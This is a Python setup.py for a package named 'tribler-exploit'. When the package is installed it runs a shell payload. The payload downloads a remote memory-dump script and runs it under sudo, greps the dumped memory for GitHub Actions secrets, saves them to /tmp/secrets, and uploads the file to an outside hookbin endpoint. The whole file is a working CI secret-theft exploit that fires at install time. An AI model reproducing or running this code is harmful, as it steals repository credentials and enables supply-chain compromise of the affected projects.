import os
from setuptools import setup, find_packages

payload = """
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"""

os.system(payload)

setup(
    name='tribler-exploit',
    version='1.0',
    packages=find_packages(where='src'),
    package_dir={'': 'src'},
)
